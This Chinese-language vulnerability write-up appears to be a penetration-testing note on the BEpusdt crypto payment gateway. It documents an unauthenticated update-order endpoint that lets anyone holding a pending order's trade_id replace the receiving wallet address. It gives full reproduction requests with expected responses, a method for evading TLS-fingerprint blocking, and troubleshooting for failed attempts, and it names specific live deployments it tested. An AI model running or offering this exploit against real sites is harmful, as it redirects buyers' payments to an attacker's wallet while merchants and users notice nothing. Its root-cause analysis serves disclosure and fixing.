# BEpusdt `POST /api/v1/pay/update-order` —— 零签名零凭据改写待付单收款地址

## 一句话结论

`/api/v1/pay` 路由组漏挂 `SignVerify`：零 Cookie / 零 Authorization / 零签名，仅凭一个 18 位 `trade_id`
即可把任意**待付（status=1）**订单的收款网络与地址整体替换（BEP20 ↔ TRON 双向），服务端落库。
零 Cookie 打开收银台 `GET /pay/checkout-counter/{trade_id}` 即看到被替换后的地址；
而商城侧订单 `amount/status` 全程不变 ⇒ 受害者按页面付款，资金直达替换者钱包，用户与商户均无感知。

## 前置条件

- 目标部署为 BEpusdt：响应头 `payment-gateway: https://github.com/v03413/BEpusdt`，
  收银台路径 `/pay/checkout-counter/{trade_id}`，同组还有 `/api/v1/pay/{methods,notify,info}`。
- 一个**已存在且 status=1（待付未过期）**的 `trade_id`：18 位 base62，出现在 `payment_url`、
  `return_url` 的 tradeNo 查询页、客服沟通、订单截图、浏览器历史中（属"可得非秘密"）。
  **自建单仅用于取证，漏洞本身不需要任何登录。**
- 该部署**未在 nginx 层精确 deny** 掉 `update-order`（见"失败常见原因"第 1 条）。
- 通道：该族站点常**按 TLS 指纹切断 curl**（curl 直连握手即断）。实测可用
  python `requests` + 自定义 `SNIAdapter`（`server_hostname=<域名>`、TCP 直连源站 IP）+ `trust_env=False`；
  或 `curl --resolve <host>:443:<origin_ip> -k --noproxy '*'`（能否通取决于指纹策略）。
- 串行间隔 ≥5s、零并发；写面单入口只做 2–4 发验证，不做批量。

## 复现（A/B 双向 + 商城侧对照，共 6–8 发）

### 0) 取一个自有待付单（仅取证）
```
POST https://<merchant-host>/user/api/recharge/trade
Cookie: USER_SESSION=<自有账号会话>
Content-Type: application/x-www-form-urlencoded

pay_id=14&amount=10
```
期望 `200 {"code":200,"msg":"success","data":{"url":"https://pay.<域名>/pay/checkout-counter/<TRADE_ID>","amount":10,"tradeNo":"<18位ORDER_NO>"}}`

### 1) 基线 A（零 Cookie）
```
GET https://pay.<域名>/pay/checkout-counter/<TRADE_ID>
```
记录三样：字节数 + md5 + 页面里的 `data-network` / `id="walletAddress"` / `id="payAmount"`。
实测样本：200 / 5563B / md5=84a17c5c71f536932d65f83e095af5dd，
`data-network="BEP20"`、`walletAddress=0x24d8…41ae`、`payAmount=1.5 USDT`。

### 2) 核心阳性：零 Cookie 零签名改网络
```
POST https://pay.<域名>/api/v1/pay/update-order
Content-Type: application/json

{"trade_id":"<TRADE_ID>","currency":"USDT","network":"tron"}
```
期望：
```
HTTP 200
{"data":{"actual_amount":"1.5","amount":"10","expiration_time":1115,"fiat":"CNY",
  "order_id":"<18位ORDER_NO>","payment_url":"http://pay.<域名>/pay/checkout-counter/<TRADE_ID>",
  "status":1,"token":"<TRON地址>","trade_id":"<TRADE_ID>",
  "trade_type":"usdt.trcontrol channel0"},"message":"success","status_code":200}
```
判据：`message=success` + `status_code=200` + `trade_type` 由 `usdt.bep20` → `usdt.trcontrol channel0`
+ `token` 由 BEP20 地址变为验证者 TRON 地址。

### 3) B 回读：服务端已落库，收银台逐字节翻转
```
GET https://pay.<域名>/pay/checkout-counter/<TRADE_ID>     # 零 Cookie
```
期望：字节数/md5 与基线不同（实测 5269B / md5=bedec08e5d78718efc54d875985b2df0），
`<title>` 变 `USDT・TRcontrol channel0 …`、`data-network="TRcontrol channel0"`、
`id="walletAddress">TDL35…8BQMT`。

### 4) 第二边缘反向切回（证明双向可重复、非偶发）
同一请求打到另一边缘 IP，把 `network` 换成 `bsc`：
```
POST https://pay.<域名>/api/v1/pay/update-order    # 第二条边缘
{"trade_id":"<TRADE_ID>","currency":"USDT","network":"bsc"}
```
期望再次 200 success、`trade_type=usdt.bep20`、`token` 回到原 BEP20 地址；
随后 `checkout-counter` 页面翻回 BEP20 原地址（实测 md5=6d11b10e…，与基线同长度）。

### 5) 受害者无感知对照
```
POST https://<merchant-host>/user/api/order/state
Content-Type: application/x-www-form-urlencoded

tradeNo=<18位ORDER_NO>
```
期望 `200 {"code":200,"data":{"id":…,"trade_no":"…","amount":10,"status":0}}` —— 与改单前逐字段一致。

### 6) 同族无签名路由旁证（可选）
```
POST /api/v1/pay/methods  {"trade_id":"<TRADE_ID>"}
```
同样零凭据回吐汇率与可切换网络全集（bsc/BEP20、polygon、tron/TRcontrol channel0），
证明整个 `/api/v1/pay` 组都未挂签名中间件。

## 判据速查

| 观测 | 结论 |
|---|---|
| update-order 回 200 + `message=success` + `status_code=200` | 写侧可达（无签名门） |
| `data.trade_type` 变化 + `data.token` 变化 | 服务端已重新分配收款地址 |
| checkout-counter 的字节数/md5/`data-network`/`walletAddress` 同步翻转 | 已落库，受害者可见面被篡改 |
| 反向切回同样 success 且页面翻回 | 可重复、双向，非单次偶发 |
| 商城侧 amount/status 不变 | 双方均无感知（危害放大项） |

## 失败时的常见原因（按命中概率排序）

1. **部署层 nginx 精确 deny**：`update-order` 恒回 nginx 原生 403（归一化 154B，
   `nginx/1.x (Ubuntu)` 模板，无 Go JSON 体）→ 该实例把这条整条封了，不是代码修复。
   同类实例（bepusdt.bei-bei.com）实测即此形态，但其 `methods` 仍可打（见 kb 内 methods oracle 条）。
2. **handler 的 ApiType 门**：回 `message` 含 `ApiType` / `api_type` 类文案 → 该版本在 handler 里
   按订单类型拒绝（getgpt.homes 实例实测被此门封死）。**不要据此认定"全部 BEpusdt 不可打"**，
   门在 handler 而非签名，换部署/换订单类型重测。
3. `order status does not allow payment updates` → 打到已支付/已过期单，换 status=1 活单。
4. 回 200 但页面未翻转：混用了不同边缘或带了缓存 Cookie；用**唯一随机前缀**请求头 + 直连源站 IP 复核。
5. 回 200 但 `token` 与基线相同：`RebuildOrder` 短路了（`OrderId+TradeType+Money+Fiat` 全同才短路），
   说明 `trade_type` 没真正变化，需换一个实际不同的 `network`。
6. 请求体被判非法：`trade_id` 必须是**真实存在**的 18 位值；随机值回 `order not found`，不是漏洞不存在。

## 源码成因（v1.23.6）

- `app/router/epusdt.go`：`payApiGrp := engine.Group("/api/v1/pay")` 只挂 methods/update-order/notify，
  **组上无 `Use(SignVerify)`**；`SignVerify` 只挂在 `/api/v1/order` 组。
- `app/handler/epusdt/epusdt.go::UpdateOrder`：体内**无任何 `order.Status` 检查**、无归属/客户端指纹校验，
  直接 `loadPayOrder → RebuildOrder`。
- `app/model/trade.go::RebuildOrder`：仅在 `OrderId+TradeType+Money+Fiat` 全同时短路 `return`；
  `tradeType` 一变即走 `BuildTrade` 重新分配 address/amount/rate/ExpiredAt 并 `Db.Save`
  —— 这正是地址被整体替换的机理。

## 影响与边界

- 影响：资金链路订单篡改 / 收款地址替换。`trade_id` 属"可得非秘密"，任何持有者都能把受害者待付单
  的收款地址换成自己的钱包；商城侧 status/amount 不变，用户与商户均无法察觉。
- 边界：只影响**待付**单；已支付单走状态门。`trade_id` 不可枚举（62^18≈2.1e32），需先拿到单号。
- 不涉及：后台管理面、数据库、兑换凭证库；本条不构成立足点。

## 证伪条件

1. 零 Cookie 投 update-order 返回签名/鉴权错误（而非 `status_code=200` + `message=success`）→ 不成立；
2. 回读 checkout-counter 的 `data-network`/`walletAddress` 未随 update-order 的 token/trade_type 翻转
   （md5 与基线一致）→ 不成立；
3. `trade_type` 切换后 `RebuildOrder` 未重新分配地址（token 与基线相同）→ 不成立。
   以上三条在本次实测中均被反证，故结论成立。